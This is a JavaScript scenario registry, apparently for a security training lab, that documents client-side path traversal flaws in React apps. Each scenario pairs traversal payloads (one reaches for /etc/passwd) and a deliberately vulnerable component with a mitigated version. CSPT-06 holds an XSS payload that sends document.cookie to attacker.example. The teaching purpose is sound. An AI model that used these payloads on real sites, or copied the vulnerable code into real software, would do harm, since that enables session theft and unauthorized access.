/**
 * CSPT Scenario Registry
 *
 * Each scenario documents a Client-Side Path Traversal vulnerability pattern.
 * Sources: Doyensec CSPT research, PortSwigger Web Security Academy, OWASP,
 * MDN Web Docs, React Router documentation.
 *
 * References:
 *   - https://blog.doyensec.com/tags/cspt/
 *   - https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses
 *   - https://owasp.org/www-project-top-ten/
 *   - https://developer.mozilla.org/en-US/docs/Web/API/URL
 */

export const CATEGORIES = {
  ROUTING: 'Routing / Input',
  REQUEST: 'Request / Fetch',
  RENDERING: 'Rendering / XSS Chain',
  FILE_ASSET: 'File / Asset',
  DYNAMIC_LOAD: 'Dynamic Loading',
  ADVANCED: 'Advanced',
};

export const SEVERITIES = {
  CRITICAL: 'critical',
  HIGH: 'high',
  MEDIUM: 'medium',
  LOW: 'low',
  INFO: 'info',
};

const scenarios = [
  // ----------------------------------------------------------------
  // ROUTING / INPUT
  // ----------------------------------------------------------------
  {
    id: 'CSPT-01',
    slug: 'useparams-traversal',
    title: 'useParams Path Traversal',
    category: CATEGORIES.ROUTING,
    severity: SEVERITIES.CRITICAL,
    description:
      'A React component reads a route parameter via useParams() and uses it directly to construct an API request path without validation, allowing an attacker to craft a URL that traverses beyond the intended API scope.',
    source: 'useParams() from React Router',
    sink: 'fetch() / axios.get()',
    payloads: [
      '../admin',
      '../../internal/config',
      '../users/1/../../../admin',
      '%2e%2e%2fadmin',
      '..%2fadmin',
      '%252e%252e%252fadmin',
    ],
    constructedUrl: '/api/reports/../admin',
    resolvedPath: '/api/admin',
    impact:
      'Attacker can reach unintended API endpoints (e.g., /api/admin, /api/users) that the application never intended to expose through this code path. When combined with a CSRF vector or a backend that does not re-validate the caller, this can result in unauthorized data access or privilege escalation.',
    why:
      'The browser resolves relative path segments before sending the HTTP request. A value like "../admin" injected into a URL string causes the browser (or the fetch() URL resolver) to normalize the path, effectively removing a path component and reaching an adjacent or parent route.',
    exploitation:
      'An attacker shares a crafted link: /app/reports/%2e%2e%2fadmin. The React router matches the outer route, passes the decoded param "../../admin" to the component, which constructs fetch("/api/reports/../../admin"). The browser normalizes this to GET /api/admin, bypassing any route-level auth guard on /api/admin.',
    vulnerableCode: `// VULNERABLE - CSPT-01
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

export function ReportViewer() {
  const { reportId } = useParams();
  const [data, setData] = useState(null);

  useEffect(() => {
    // VULNERABILITY: reportId is injected directly into the path.
    // If reportId = '../admin', the resolved URL becomes /api/admin.
    fetch(\`/api/reports/\${reportId}\`)
      .then(res => res.json())
      .then(setData);
  }, [reportId]);

  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-01
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

// Allowlist: only alphanumeric characters and hyphens are valid report IDs.
const SAFE_ID_PATTERN = /^[a-zA-Z0-9-]{1,64}$/;

export function ReportViewer() {
  const { reportId } = useParams();
  const [data, setData] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    if (!SAFE_ID_PATTERN.test(reportId)) {
      setError('Invalid report identifier.');
      return;
    }

    // Safe: reportId is validated; no traversal characters can reach fetch().
    fetch(\`/api/reports/\${reportId}\`)
      .then(res => res.json())
      .then(setData)
      .catch(() => setError('Failed to load report.'));
  }, [reportId]);

  if (error) return <p className="error">{error}</p>;
  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'An allowlist regular expression rejects any input containing path traversal characters (dots, slashes, percent signs) before it can reach fetch(). The check runs before any network call, so a malformed ID is rejected client-side. The backend should perform the same validation independently.',
    hardening: [
      'Enforce equivalent validation on the backend; never trust client-supplied path segments.',
      'Use an ID-based lookup rather than embedding the ID directly in the URL path (e.g., GET /api/reports?id=123).',
      'Configure a Content Security Policy (CSP) to limit which origins the application can contact.',
      'Apply rate limiting and access control at the API gateway level.',
    ],
    references: [
      {
        label: 'Doyensec - CSPT Research',
        url: 'https://blog.doyensec.com/2023/02/16/cspt2csrf.html',
      },
      {
        label: 'MDN - URL resolution',
        url: 'https://developer.mozilla.org/en-US/docs/Web/API/URL/URL',
      },
      {
        label: 'OWASP Path Traversal',
        url: 'https://owasp.org/www-community/attacks/Path_Traversal',
      },
    ],
  },

  // ----------------------------------------------------------------
  {
    id: 'CSPT-02',
    slug: 'usesearchparams-traversal',
    title: 'useSearchParams Fetch Traversal',
    category: CATEGORIES.ROUTING,
    severity: SEVERITIES.HIGH,
    description:
      'A component reads a query parameter from the URL via useSearchParams() and interpolates it into a fetch() call path. Attacker-controlled query strings can redirect the request to unintended internal endpoints.',
    source: 'useSearchParams() query parameter',
    sink: 'fetch()',
    payloads: [
      '?target=../users',
      '?target=../../internal/config',
      '?target=%2e%2e%2fusers',
      '?target=..%2fusers',
    ],
    constructedUrl: '/api/proxy/../users',
    resolvedPath: '/api/users',
    impact:
      'An attacker who can control the query string (via phishing link, open redirect, or stored injection) can cause the application to make requests to /api/users, /api/admin, or /internal/config from the victim browser, leaking session-authenticated responses.',
    why:
      'Query parameters are not sanitized by the browser URL parser in the same way as path components; however, when the parameter value is concatenated into a URL path string passed to fetch(), the URL constructor resolves any ".." sequences in that composed path before the HTTP request is sent.',
    exploitation:
      'Attacker sends victim: /dashboard?target=../users. Component calls fetch("/api/proxy/../users"), which the URL resolver normalizes to /api/users. The authenticated request returns user list data, which the attacker can exfiltrate via a CSRF chain.',
    vulnerableCode: `// VULNERABLE - CSPT-02
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

export function ProxyFetcher() {
  const [params] = useSearchParams();
  const target = params.get('target') ?? '';
  const [result, setResult] = useState(null);

  useEffect(() => {
    if (!target) return;
    // VULNERABILITY: target from query string is appended to a path prefix.
    fetch(\`/api/proxy/\${target}\`)
      .then(res => res.json())
      .then(setResult);
  }, [target]);

  return <pre>{JSON.stringify(result, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-02
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

// Define explicit allowed targets; nothing outside this set is accepted.
const ALLOWED_TARGETS = new Set(['reports', 'metrics', 'status']);

export function ProxyFetcher() {
  const [params] = useSearchParams();
  const target = params.get('target') ?? '';
  const [result, setResult] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    if (!ALLOWED_TARGETS.has(target)) {
      setError(\`Unknown target: \${JSON.stringify(target)}\`);
      return;
    }

    // Safe: target is constrained to a known-safe set of strings.
    fetch(\`/api/proxy/\${target}\`)
      .then(res => res.json())
      .then(setResult)
      .catch(() => setError('Fetch failed.'));
  }, [target]);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(result, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'An explicit allowlist (Set of known-good strings) replaces open-ended string interpolation. Any value not in the set is rejected before reaching fetch(). This eliminates traversal because the only accepted values are literals with no path separators.',
    hardening: [
      'Validate the target value server-side before acting on the proxied request.',
      'Avoid designing proxy endpoints that accept arbitrary downstream paths from clients.',
      'Log and alert on unexpected query parameter values reaching the proxy.',
    ],
    references: [
      {
        label: 'PortSwigger - SSRF via path traversal',
        url: 'https://portswigger.net/web-security/ssrf',
      },
      {
        label: 'React Router - useSearchParams',
        url: 'https://reactrouter.com/en/main/hooks/use-search-params',
      },
    ],
  },

  // ----------------------------------------------------------------
  {
    id: 'CSPT-03',
    slug: 'hash-traversal',
    title: 'Location Hash Path Traversal',
    category: CATEGORIES.ROUTING,
    severity: SEVERITIES.MEDIUM,
    description:
      'A component reads window.location.hash directly and uses the decoded value to construct a fetch URL. Since hash values are not sent to the server by default, developers often overlook sanitizing them, yet they reach JavaScript unchanged.',
    source: 'window.location.hash',
    sink: 'fetch()',
    payloads: [
      '#../admin',
      '#../../internal/config',
      '#%2e%2e/admin',
    ],
    constructedUrl: '/api/sections/../admin',
    resolvedPath: '/api/admin',
    impact:
      'The hash value bypasses server-side logging and some WAF rules (since it is not transmitted to the server), yet it can still influence client-side fetch() calls to reach unintended endpoints.',
    why:
      'window.location.hash is fully attacker-controlled via a crafted URL fragment. When decoded and concatenated into a path, ".." sequences are resolved by the URL constructor, allowing traversal beyond the intended prefix.',
    exploitation:
      'Attacker crafts: /app/docs#../admin. JavaScript reads location.hash, strips "#", gets "../admin", constructs fetch("/api/sections/../admin"), which resolves to GET /api/admin.',
    vulnerableCode: `// VULNERABLE - CSPT-03
import { useEffect, useState } from 'react';

export function SectionLoader() {
  const [content, setContent] = useState(null);

  useEffect(() => {
    const hash = window.location.hash.slice(1); // remove '#'
    if (!hash) return;

    // VULNERABILITY: hash is attacker-controlled and not sanitized.
    fetch(\`/api/sections/\${hash}\`)
      .then(res => res.json())
      .then(setContent);

    const onHashChange = () => {
      const h = window.location.hash.slice(1);
      fetch(\`/api/sections/\${h}\`)
        .then(res => res.json())
        .then(setContent);
    };

    window.addEventListener('hashchange', onHashChange);
    return () => window.removeEventListener('hashchange', onHashChange);
  }, []);

  return <pre>{JSON.stringify(content, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-03
import { useEffect, useState } from 'react';

const SAFE_SECTION = /^[a-z0-9-]{1,32}$/;

function fetchSection(raw, setContent, setError) {
  // Decode once to handle encoded traversal sequences.
  let decoded;
  try {
    decoded = decodeURIComponent(raw);
  } catch {
    setError('Malformed hash value.');
    return;
  }

  if (!SAFE_SECTION.test(decoded)) {
    setError('Invalid section identifier in fragment.');
    return;
  }

  fetch(\`/api/sections/\${decoded}\`)
    .then(res => res.json())
    .then(setContent)
    .catch(() => setError('Failed to load section.'));
}

export function SectionLoader() {
  const [content, setContent] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    const hash = window.location.hash.slice(1);
    if (hash) fetchSection(hash, setContent, setError);

    const onHashChange = () => {
      const h = window.location.hash.slice(1);
      fetchSection(h, setContent, setError);
    };

    window.addEventListener('hashchange', onHashChange);
    return () => window.removeEventListener('hashchange', onHashChange);
  }, []);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(content, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'The mitigation first decodes the hash value (to catch percent-encoded traversal sequences), then applies an allowlist regex. Decoding before validation is critical: validating the raw encoded string while the URL constructor later decodes it creates a bypass window.',
    hardening: [
      'Prefer storing section state in React Router state rather than the URL hash.',
      'Never rely solely on client-side validation; apply the same allowlist on the server.',
      'Consider if dynamic hash-driven fetching is necessary, or if server-side rendering can eliminate the pattern.',
    ],
    references: [
      {
        label: 'MDN - Location.hash',
        url: 'https://developer.mozilla.org/en-US/docs/Web/API/Location/hash',
      },
      {
        label: 'Doyensec CSPT2CSRF',
        url: 'https://blog.doyensec.com/2023/02/16/cspt2csrf.html',
      },
    ],
  },

  // ----------------------------------------------------------------
  // REQUEST / FETCH
  // ----------------------------------------------------------------
  {
    id: 'CSPT-04',
    slug: 'axios-traversal',
    title: 'Axios Interceptor Auth Leakage',
    category: CATEGORIES.REQUEST,
    severity: SEVERITIES.CRITICAL,
    description:
      'An Axios instance is configured with a request interceptor that appends an Authorization header to every outgoing request. When a user-controlled value is interpolated into the request URL, a traversal payload can redirect the request (and the attached token) to an unintended endpoint.',
    source: 'User-controlled route parameter / props',
    sink: 'axios.get() with Authorization interceptor',
    payloads: [
      '../admin/settings',
      '../../internal/keys',
      '%2e%2e%2fadmin%2fsettings',
    ],
    constructedUrl: '/api/documents/../admin/settings',
    resolvedPath: '/api/admin/settings',
    impact:
      'The session bearer token is forwarded to /api/admin/settings (or any other endpoint reachable via traversal), potentially leaking privileged data or performing authenticated actions against endpoints that do not expect authenticated requests from this code path.',
    why:
      'Axios resolves relative URLs before the HTTP request is dispatched. Because the interceptor fires after URL construction, the Authorization header is appended to the already-resolved (traversed) URL, so the token reaches the unintended endpoint.',
    exploitation:
      "A social-engineering attack leads the victim to /app/documents/%2e%2e%2fadmin%2fsettings. The component reads the decoded value from useParams, constructs axios.get('/api/documents/../admin/settings'), the interceptor attaches Bearer <token>, Axios resolves the URL to GET /api/admin/settings with a valid auth token.",
    vulnerableCode: `// VULNERABLE - CSPT-04
// api/client.js - shared Axios instance
import axios from 'axios';

export const apiClient = axios.create({ baseURL: '/api' });

// Interceptor attaches auth token to ALL requests from this instance.
apiClient.interceptors.request.use(config => {
  const token = localStorage.getItem('auth_token');
  if (token) config.headers.Authorization = \`Bearer \${token}\`;
  return config;
});

// DocumentViewer.jsx
import { useParams } from 'react-router-dom';
import { apiClient } from '../api/client';
import { useEffect, useState } from 'react';

export function DocumentViewer() {
  const { docId } = useParams();
  const [doc, setDoc] = useState(null);

  useEffect(() => {
    // VULNERABILITY: docId is not validated before being used in the path.
    // If docId = '../admin/settings', the auth token reaches /api/admin/settings.
    apiClient.get(\`/documents/\${docId}\`).then(r => setDoc(r.data));
  }, [docId]);

  return <pre>{JSON.stringify(doc, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-04
// api/client.js
import axios from 'axios';

export const apiClient = axios.create({ baseURL: '/api' });

apiClient.interceptors.request.use(config => {
  const token = localStorage.getItem('auth_token');
  if (token) config.headers.Authorization = \`Bearer \${token}\`;
  return config;
});

// DocumentViewer.jsx - with validation
import { useParams } from 'react-router-dom';
import { apiClient } from '../api/client';
import { useEffect, useState } from 'react';

const SAFE_DOC_ID = /^[a-zA-Z0-9_-]{1,64}$/;

export function DocumentViewer() {
  const { docId } = useParams();
  const [doc, setDoc] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    if (!SAFE_DOC_ID.test(docId)) {
      setError('Invalid document identifier.');
      return;
    }

    apiClient
      .get(\`/documents/\${docId}\`)
      .then(r => setDoc(r.data))
      .catch(() => setError('Could not retrieve document.'));
  }, [docId]);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(doc, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'Validating the document ID with a strict allowlist regex before passing it to Axios prevents traversal sequences from reaching the URL construction step. The Authorization header then only reaches the intended /api/documents/<id> endpoint.',
    hardening: [
      'Scope the Axios instance baseURL to the exact prefix and reject any resolved URLs that escape that prefix in the interceptor.',
      'Consider checking the final resolved URL in the request interceptor and aborting if it does not start with the expected prefix.',
      'Store session tokens in HttpOnly cookies rather than localStorage to reduce exfiltration surface.',
    ],
    references: [
      {
        label: 'Axios - Interceptors',
        url: 'https://axios-http.com/docs/interceptors',
      },
      {
        label: 'OWASP - Sensitive Data Exposure',
        url: 'https://owasp.org/www-project-top-ten/2017/A3_2017-Sensitive_Data_Exposure',
      },
    ],
  },

  // ----------------------------------------------------------------
  {
    id: 'CSPT-05',
    slug: 'proxy-endpoint-abuse',
    title: 'Client-Controlled Proxy Endpoint Abuse',
    category: CATEGORIES.REQUEST,
    severity: SEVERITIES.HIGH,
    description:
      'An application exposes a /proxy route that accepts a target path from the client. The React component reads this from a URL parameter and forwards the request server-side. Path traversal in the target parameter reaches internal-only API segments.',
    source: 'URL query parameter (?path=)',
    sink: 'fetch() to /proxy endpoint',
    payloads: [
      '?path=../internal/config',
      '?path=%2e%2e/internal/config',
      '?path=../../etc/passwd',
      '?path=..%2Finternal%2Fkeys',
    ],
    constructedUrl: '/proxy?path=../internal/config',
    resolvedPath: '/internal/config (server resolves the proxy target)',
    impact:
      'An attacker can make the server-side proxy reach /internal/config, /internal/keys, or similar endpoints that are blocked from direct client access but reachable internally. This is a client-side contribution to a Server-Side Request Forgery (SSRF) pattern.',
    why:
      'The proxy endpoint trusts the client-supplied path parameter without normalizing or restricting it. Even if the parameter is delivered as a query string (not path segment), the server constructs a full URL from it, resolving ".." relative to the base.',
    exploitation:
      'Victim visits /app?path=../internal/config. React calls fetch("/proxy?path=../internal/config"). The backend proxy resolves this to an HTTP call to http://internal-service/api/../internal/config = http://internal-service/internal/config, returning sensitive configuration data.',
    vulnerableCode: `// VULNERABLE - CSPT-05
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

export function DataProxy() {
  const [params] = useSearchParams();
  const path = params.get('path') ?? '';
  const [data, setData] = useState(null);

  useEffect(() => {
    if (!path) return;
    // VULNERABILITY: 'path' is sent unvalidated to a server-side proxy.
    // The proxy will resolve path traversal segments server-side.
    fetch(\`/proxy?path=\${encodeURIComponent(path)}\`)
      .then(res => res.json())
      .then(setData);
  }, [path]);

  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-05
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

// Explicit allowlist of paths the proxy may forward.
const ALLOWED_PROXY_PATHS = [
  '/api/public/status',
  '/api/public/metrics',
  '/api/public/version',
];

export function DataProxy() {
  const [params] = useSearchParams();
  const rawPath = params.get('path') ?? '';
  const [data, setData] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    if (!rawPath) return;

    // Decode before comparison to prevent encoding bypass.
    let decoded;
    try {
      decoded = decodeURIComponent(rawPath);
    } catch {
      setError('Malformed path parameter.');
      return;
    }

    if (!ALLOWED_PROXY_PATHS.includes(decoded)) {
      setError('Requested path is not permitted.');
      return;
    }

    fetch(\`/proxy?path=\${encodeURIComponent(decoded)}\`)
      .then(res => res.json())
      .then(setData)
      .catch(() => setError('Proxy request failed.'));
  }, [rawPath]);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'The client-side allowlist decodes the parameter first (preventing encoding bypass) and then matches against an exact list of permitted paths. The server-side proxy must apply the same restriction independently, because client-side validation alone is bypassable.',
    hardening: [
      'On the server, parse the resolved URL and verify it starts with an approved base prefix.',
      'Do not expose a general-purpose proxy to client applications.',
      'Restrict internal service communication to a dedicated backend gateway that the client never configures directly.',
    ],
    references: [
      {
        label: 'PortSwigger - SSRF',
        url: 'https://portswigger.net/web-security/ssrf',
      },
      {
        label: 'OWASP - SSRF Prevention',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html',
      },
    ],
  },

  // ----------------------------------------------------------------
  // RENDERING / XSS CHAINS
  // ----------------------------------------------------------------
  {
    id: 'CSPT-06',
    slug: 'dangerous-innerhtml-chain',
    title: 'CSPT to dangerouslySetInnerHTML XSS Chain',
    category: CATEGORIES.RENDERING,
    severity: SEVERITIES.CRITICAL,
    description:
      'A two-stage attack: (1) CSPT causes the application to fetch attacker-controlled content from a traversed endpoint, (2) the fetched content is rendered via dangerouslySetInnerHTML, resulting in XSS. The traversal moves the fetch target to an endpoint the attacker can influence.',
    source: 'useParams() route parameter',
    sink: 'dangerouslySetInnerHTML',
    payloads: [
      '../attacker-controlled-api',
      '%2e%2e%2fattacker-controlled-api',
    ],
    constructedUrl: '/api/content/../attacker-controlled-api',
    resolvedPath: '/api/attacker-controlled-api',
    impact:
      'Full reflected XSS in the context of the vulnerable application origin. An attacker who controls the content at the traversed endpoint can execute arbitrary JavaScript in the victim session, steal cookies, exfiltrate tokens, or perform actions on behalf of the user.',
    why:
      'dangerouslySetInnerHTML instructs React to bypass its XSS escaping and inject HTML directly into the DOM. Combined with a CSPT that redirects a fetch to an attacker-influenced response, this creates a reliable XSS delivery mechanism from a path traversal primitive.',
    exploitation:
      'Attacker controls /api/attacker-controlled-api. Victim visits /view/%2e%2e%2fattacker-controlled-api. Component fetches /api/content/../attacker-controlled-api (resolves to /api/attacker-controlled-api). Response contains <img src=x onerror="fetch(\'https://attacker.example/?\'+document.cookie)">. Component passes this to dangerouslySetInnerHTML. XSS fires.',
    vulnerableCode: `// VULNERABLE - CSPT-06
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

export function ContentRenderer() {
  const { contentId } = useParams();
  const [html, setHtml] = useState('');

  useEffect(() => {
    // VULNERABILITY 1: contentId not validated (CSPT).
    fetch(\`/api/content/\${contentId}\`)
      .then(res => res.text())
      .then(raw => {
        // VULNERABILITY 2: fetched content rendered as raw HTML (XSS).
        setHtml(raw);
      });
  }, [contentId]);

  // Any HTML returned by the (traversed) endpoint executes in this origin.
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}`,
    mitigatedCode: `// MITIGATED - CSPT-06
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

const SAFE_CONTENT_ID = /^[a-zA-Z0-9_-]{1,64}$/;

// A real implementation should use a vetted HTML sanitization library
// such as DOMPurify (https://github.com/cure53/DOMPurify).
// For this lab we demonstrate the structural pattern.
function sanitizeHtml(raw) {
  // In production: return DOMPurify.sanitize(raw, { USE_PROFILES: { html: true } });
  // Minimal demonstration: strip all tags.
  const div = document.createElement('div');
  div.textContent = raw;
  return div.innerHTML; // Escaped text, no executable HTML.
}

export function ContentRenderer() {
  const { contentId } = useParams();
  const [html, setHtml] = useState('');
  const [error, setError] = useState(null);

  useEffect(() => {
    // Fix 1: Validate the ID before constructing the URL.
    if (!SAFE_CONTENT_ID.test(contentId)) {
      setError('Invalid content identifier.');
      return;
    }

    fetch(\`/api/content/\${contentId}\`)
      .then(res => res.text())
      .then(raw => {
        // Fix 2: Sanitize fetched content before rendering.
        setHtml(sanitizeHtml(raw));
      })
      .catch(() => setError('Failed to load content.'));
  }, [contentId]);

  if (error) return <p>{error}</p>;
  // Safe: sanitized content only; no executable HTML from attacker.
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}`,
    mitigationExplanation:
      'Two independent defenses are applied: (1) ID validation prevents the CSPT, ensuring fetch() only reaches the intended endpoint. (2) HTML sanitization prevents XSS even if the fetched content is malicious. Both layers must be present; defense-in-depth ensures that failure of one does not result in exploitation.',
    hardening: [
      'Use DOMPurify.sanitize() with a strict policy rather than a minimal textContent escape.',
      'Set Content-Security-Policy to restrict script execution even if XSS occurs.',
      'Avoid dangerouslySetInnerHTML where plain text or React components can be used instead.',
      'Return structured JSON from APIs rather than raw HTML to eliminate the HTML injection surface.',
    ],
    references: [
      {
        label: 'React - dangerouslySetInnerHTML',
        url: 'https://react.dev/reference/react-dom/components/common#dangerously-setting-the-inner-html',
      },
      {
        label: 'DOMPurify',
        url: 'https://github.com/cure53/DOMPurify',
      },
      {
        label: 'PortSwigger - XSS',
        url: 'https://portswigger.net/web-security/cross-site-scripting',
      },
    ],
  },

  // ----------------------------------------------------------------
  // FILE / ASSET
  // ----------------------------------------------------------------
  {
    id: 'CSPT-07',
    slug: 'iframe-src-traversal',
    title: 'iframe src Path Traversal',
    category: CATEGORIES.FILE_ASSET,
    severity: SEVERITIES.HIGH,
    description:
      'A component sets the src attribute of an iframe based on a user-supplied route parameter. Path traversal payloads cause the iframe to load content from unintended origins or internal endpoints, enabling UI redressing or same-origin content leakage.',
    source: 'useParams() route parameter',
    sink: 'iframe src attribute',
    payloads: [
      '../admin/panel',
      '../../internal/dashboard',
      '%2e%2e%2fadmin%2fpanel',
    ],
    constructedUrl: '/embed/../admin/panel',
    resolvedPath: '/admin/panel',
    impact:
      "The iframe loads the admin panel or internal dashboard. If the attacker can influence the page surrounding the iframe (e.g., via a reflected or stored vector), this enables UI redressing. On a same-origin application, JavaScript in the parent page can access iframe.contentDocument, leaking the framed page's content.",
    why:
      'The browser resolves the src attribute URL relative to the document origin. A ".." sequence in the src value traverses to a parent path segment, loading content outside the intended /embed/ prefix. Unlike fetch(), there is no URL constructor check -- the browser handles resolution directly.',
    exploitation:
      'Victim visits /app/embed/%2e%2e%2fadmin%2fpanel. The iframe src becomes /embed/../admin/panel, which the browser resolves to /admin/panel. The admin panel loads in the iframe. If the parent page is under attacker control (via XSS or open redirect), iframe.contentDocument can be read.',
    vulnerableCode: `// VULNERABLE - CSPT-07
import { useParams } from 'react-router-dom';

export function EmbedViewer() {
  const { embedId } = useParams();

  // VULNERABILITY: embedId injected into iframe src without validation.
  return (
    <div className="embed-container">
      <iframe
        src={\`/embed/\${embedId}\`}
        title="Embedded Content"
        width="100%"
        height="600"
      />
    </div>
  );
}`,
    mitigatedCode: `// MITIGATED - CSPT-07
import { useParams } from 'react-router-dom';
import { useMemo } from 'react';

const SAFE_EMBED_ID = /^[a-zA-Z0-9_-]{1,64}$/;
// Only allow embedding from this explicit prefix.
const EMBED_BASE = '/embed/';

export function EmbedViewer() {
  const { embedId } = useParams();

  const safeSrc = useMemo(() => {
    if (!SAFE_EMBED_ID.test(embedId)) return null;
    // Construct the URL and verify it starts with the expected prefix.
    const constructed = \`\${EMBED_BASE}\${embedId}\`;
    if (!constructed.startsWith(EMBED_BASE)) return null;
    return constructed;
  }, [embedId]);

  if (!safeSrc) return <p>Invalid embed identifier.</p>;

  return (
    <div className="embed-container">
      <iframe
        src={safeSrc}
        title="Embedded Content"
        width="100%"
        height="600"
        // Restrict iframe capabilities.
        sandbox="allow-scripts allow-same-origin"
        referrerPolicy="no-referrer"
      />
    </div>
  );
}`,
    mitigationExplanation:
      'ID validation prevents traversal from reaching the src attribute. The sandbox attribute limits what the framed page can do (no form submissions, no top-level navigation, no popups). referrerPolicy prevents leaking the current URL to the framed resource.',
    hardening: [
      'Use Content-Security-Policy frame-ancestors to restrict which pages may embed your application.',
      'Use X-Frame-Options: SAMEORIGIN on admin routes.',
      'Use the sandbox attribute on all iframes with the minimum required set of permissions.',
    ],
    references: [
      {
        label: 'MDN - iframe sandbox',
        url: 'https://developer.mozilla.org/en-US/docs/Web/HTML/Element/iframe#sandbox',
      },
      {
        label: 'PortSwigger - Clickjacking',
        url: 'https://portswigger.net/web-security/clickjacking',
      },
    ],
  },

  // ----------------------------------------------------------------
  // DYNAMIC LOADING
  // ----------------------------------------------------------------
  {
    id: 'CSPT-08',
    slug: 'dynamic-import-traversal',
    title: 'Dynamic import() Path Traversal',
    category: CATEGORIES.DYNAMIC_LOAD,
    severity: SEVERITIES.HIGH,
    description:
      'A component constructs a dynamic import() path from user-supplied input. In a Webpack or Vite bundled application, the set of importable modules is constrained at build time; however, uncontrolled dynamic import expressions can still load unintended modules if the traversal reaches a different chunk path.',
    source: 'URL query parameter / route param',
    sink: 'dynamic import()',
    payloads: [
      '../AdminPanel',
      '../../sensitive/module',
      '%2e%2e%2fAdminPanel',
    ],
    constructedUrl: "import('./widgets/../AdminPanel')",
    resolvedPath: "import('./AdminPanel') - resolved by bundler/runtime",
    impact:
      'In a bundled SPA, practical exploitation depends on the bundler configuration. With Vite/Webpack magic comments, the range of importable chunks is constrained to those matching the dynamic import glob. An uncontrolled expression may still load a privileged module (e.g., admin components with embedded sensitive logic or hardcoded credentials) that should not be accessible to unauthorized users.',
    why:
      'Dynamic import() accepts any string expression at runtime. While bundlers constrain which files are included in chunks, the chunk resolution at runtime may still follow relative path semantics, particularly with explicit path segments. A traversal can move the import target outside the intended directory.',
    exploitation:
      'An attacker sets ?widget=../AdminPanel. The component calls import("./widgets/../AdminPanel"), which resolves to import("./AdminPanel"), loading the admin component bundle. If the admin component contains client-side logic gated only by a route guard (not server auth), the attacker gains access to admin UI.',
    vulnerableCode: `// VULNERABLE - CSPT-08
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState, lazy, Suspense } from 'react';

export function DynamicWidgetLoader() {
  const [params] = useSearchParams();
  const widget = params.get('widget') ?? '';
  const [Component, setComponent] = useState(null);

  useEffect(() => {
    if (!widget) return;
    // VULNERABILITY: widget value controls the import() path.
    // A traversal payload can load unintended modules.
    import(\`./widgets/\${widget}\`)
      .then(mod => setComponent(() => mod.default))
      .catch(() => setComponent(null));
  }, [widget]);

  if (!Component) return <p>Loading widget...</p>;
  return <Component />;
}`,
    mitigatedCode: `// MITIGATED - CSPT-08
import { useSearchParams } from 'react-router-dom';
import { useEffect, useState, Suspense } from 'react';

// Explicit map of permitted widget names to their import factories.
// This is the ONLY pattern that reliably constrains dynamic imports.
const WIDGET_REGISTRY = {
  chart: () => import('./widgets/ChartWidget'),
  table: () => import('./widgets/TableWidget'),
  summary: () => import('./widgets/SummaryWidget'),
};

export function DynamicWidgetLoader() {
  const [params] = useSearchParams();
  const widget = params.get('widget') ?? '';
  const [Component, setComponent] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    if (!widget) return;

    const loader = WIDGET_REGISTRY[widget];
    if (!loader) {
      setError(\`Unknown widget: \${JSON.stringify(widget)}\`);
      return;
    }

    // Safe: the import path is fixed at compile time; user input only
    // selects which pre-registered factory to invoke.
    loader()
      .then(mod => setComponent(() => mod.default))
      .catch(() => setError('Failed to load widget.'));
  }, [widget]);

  if (error) return <p>{error}</p>;
  if (!Component) return <p>Loading...</p>;

  return (
    <Suspense fallback={<p>Loading...</p>}>
      <Component />
    </Suspense>
  );
}`,
    mitigationExplanation:
      'A registry object maps string keys to pre-written import() expressions. The import paths are literals known at build time; user input only selects which registered factory to call. There is no string interpolation into import(), so traversal is impossible.',
    hardening: [
      'Never interpolate user-supplied strings directly into import() expressions.',
      'Apply server-side authorization on all API endpoints that admin components call, regardless of whether the client guard is bypassed.',
      'Use code-splitting policies that keep privileged chunks in separate, authenticated-only routes.',
    ],
    references: [
      {
        label: 'MDN - Dynamic import()',
        url: 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/import',
      },
      {
        label: 'Vite - Dynamic Import',
        url: 'https://vitejs.dev/guide/features#dynamic-import',
      },
    ],
  },

  // ----------------------------------------------------------------
  // ADVANCED
  // ----------------------------------------------------------------
  {
    id: 'CSPT-09',
    slug: 'localstorage-path-control',
    title: 'localStorage-Controlled API Path',
    category: CATEGORIES.ADVANCED,
    severity: SEVERITIES.HIGH,
    description:
      'An application stores a user-configurable API base path in localStorage and reads it at runtime to construct fetch URLs. If an attacker can write to localStorage (via XSS, subdomain takeover, or browser storage isolation bypass), they can persistently redirect API calls to traversed endpoints.',
    source: 'localStorage.getItem()',
    sink: 'fetch()',
    payloads: [
